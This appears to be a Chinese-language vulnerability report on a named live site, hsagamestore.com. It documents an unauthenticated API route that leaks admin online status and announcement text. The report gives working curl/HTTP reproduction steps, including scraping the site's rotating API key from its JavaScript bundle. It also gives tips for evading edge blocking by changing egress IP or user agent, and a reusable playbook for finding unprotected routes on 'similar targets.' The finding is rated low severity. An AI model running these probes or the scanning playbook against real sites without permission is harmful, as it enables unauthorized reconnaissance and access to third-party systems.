# hsagamestore GET /api/get-status：未纳入全站 X-API-Key 准入层

## 一句话结论

`GET /api/get-status` 完全不校验 `X-API-Key`：零凭据匿名请求即 `200 / 140B`，返回管理员在线状态
`mode`(wakeup/sleep/busy)、后台运营公告原文 `message` 与状态面板 `gif` 路径；且与携带真 key 的响应
**逐字节相同（md5 一致）**，证明该路由未执行全站 `/api/*` 的唯一准入层。同站其它 `/api/*` 缺 key
一律 `403 / 50B {"detail":"Access Denied. Invalid Authorization."}`。

## 前置条件

- 目标公网可达，**IPv4 直连**（`curl -4 --noproxy '*'`；走本机/平台 mitm 代理可能被改写或 TLS EOF → 假阴性）。
- 必须带桌面浏览器 UA。
- **无需任何凭据**：不需要账号、Cookie、Authorization，也不需要前端公开的 `X-API-Key`。

## 复现（五步，缺一步无法归因）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
H=https://hsagamestore.com
```

### 步骤 0：阴性基线（排除边缘兜底 200）

```http
GET /api/zz-q7x9k2 HTTP/2
Host: hsagamestore.com
User-Agent: <UA>
```
→ `HTTP/2 404` / 22B `{"detail":"Not Found"}`

随机路径必须 404。若随机路径也是 200，说明拿到的是网关/SPA 兜底，后续所有结论作废。

### 步骤 1：主判据 —— 零凭据读后台在线状态

```http
GET /api/get-status HTTP/2
Host: hsagamestore.com
User-Agent: <UA>
（不发送任何自定义头）
```
→
```http
HTTP/2 200
content-type: application/json
content-length: 140

{"mode":"wakeup","message":"Admin Online ...","gif":"/simg/st-online-<date>.gif"}
```

`mode` 即管理员在线状态（wakeup / sleep / busy），`message` 为后台运营公告原文。

### 步骤 2：对照 —— 带上真 X-API-Key，响应应逐字节相同

```bash
# key 现取，随构建轮换，勿抄死值
JS=$(curl -sS "$H/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
K=$(curl -sS "$H$JS" | grep -oE '[0-9a-f]{64}' | head -1)
curl -sS -4 --noproxy '*' -A "$UA" -H "X-API-Key: $K" "$H/api/get-status" -o gs_key.json -w '[%{http_code} %{size_download}]\n'
cmp -s gs_nokey.json gs_key.json && echo IDENTICAL     # 期望 IDENTICAL
```

带与不带 key 完全一致 ⇒ key 未参与该路由的鉴权判定（不是"包里没带对"）。

### 步骤 3：拒绝层基线 —— 证明全站准入层确实存在

```http
GET /api/smile/price HTTP/2
Host: hsagamestore.com
User-Agent: <UA>
（无 X-API-Key）
```
→ `HTTP/2 403` / 50B `{"detail":"Access Denied. Invalid Authorization."}`

同批 `/api/smile/stock`、`/api/idcheck/games` 同样 `403 / 50B`（md5 与 price 一致，统一拒绝层）。
这一条把"全站都不校验 key"的解释排除掉，坐实 get-status 属漏挂。

### 步骤 4：方法约束 —— 证明只读

```http
OPTIONS /api/get-status HTTP/2
Host: hsagamestore.com
User-Agent: <UA>
```
→ `HTTP/2 405` / 31B `{"detail":"Method Not Allowed"}` + `allow: GET`

只注册了 GET，**不存在写面**，不要把它写成"可改公告"。

## 判据表

| 请求 | 期望 | 含义 |
|---|---|---|
| 随机路径（无 key） | 404 / 22B | 边缘不兜底，200 可信 |
| /api/get-status 无 key | 200 / 140B 业务 JSON | **命中：路由未挂准入层** |
| /api/get-status 带真 key | 与上一步逐字节相同 | key 未参与判定 |
| /api/smile/price 无 key | 403 / 50B Invalid Authorization | 同站准入层存在 |
| OPTIONS /api/get-status | 405 + `Allow: GET` | 只读，无写面 |

## 证伪条件（任一成立则本条不成立）

1. 无 key 返回 `403 {"detail":"Access Denied. Invalid Authorization."}` → 已回补中间件，漏判消失。
2. 随机路径也返回 200 → 200 是 WAF/网关兜底，不可信。
3. 带/不带 key 响应不同（size 或 md5 不同）→ key 参与判定，不是漏挂。
4. 200 但 body 是 HTML / `{"detail":"Not Found"}` 的变体 → 是 SPA fallback，不是路由命中。

## 常见失败原因

- `403 / 50B`：目标已把该路由纳回全站 key 中间件 → 本条失效。
- `nginx HTML 403 / 162B` 或 TLS EOF / 000：出口 IP 被边缘封禁，换出口后重跑步骤 0 基线。
- 200 但 body 只有 `{"success":true}` 十几字节：打到前置伪成功桩，换出口或改直连。
- 抄死旧 X-API-Key：key 随构建轮换，必须现场从主包 grep。
- 忘了浏览器 UA：部分前置层按 UA 分流，默认 curl UA 会拿到假响应。

## 危害边界（如实标注）

- 得到：管理员是否在线（mode）、后台运营公告原文、状态面板图路径 —— 运营侧内部状态。
- 未得到：sn / code / pin / order / uid / balance / 密钥；无 innerHTML sink，无可注入 DOM 面。
- 无写面（405 + `Allow: GET`），不存在"改公告/钓鱼"升级路径。
- 真实价值集中在**结构性事实**：`X-API-Key` 不是全局中间件而是逐路由装饰，存在一批未挂准入层的
  路由，本路由是第一个被实测的非 admin 样本。定级 **low**。

## 关联条目

- `hsagamestore-admin-get-global-alert-zerocred-route-missing-a`（id 1084）：同根因的另一处样本
  （`/api/admin/get_global_alert`，admin 命名空间，回吐公告开关三字段，medium）。
- `hsagamestore-public-apikey-coupon-ticker-unauth`（id 808）：X-API-Key 的来源与更大匿名数据面。
- `hsagamestore-vpn-gb-redeem-missing-auth`（id 943）：同站另一处端点级身份校验缺失。

## 可复用打法（同类目标通用）

1. 从前端主包 grep 全部 `/api/...` 字面量，按前缀分组。
2. 每条路由发「零头」请求，记录 `code / size / body 形态`。
3. 再发「带头」（公开 API key / 任意会话）请求，与零头结果做 `cmp` / md5 diff。
4. 取交集：`零头 200 + body 含业务字段 + 与带头一致` → 漏挂准入层。
5. 必须配两条对照：随机路径 404（排除兜底）、同站需鉴权路由 403（证明准入层存在）。
6. 用 `OPTIONS` 取 `Allow` 确认方法集，避免把只读漏判写成写面。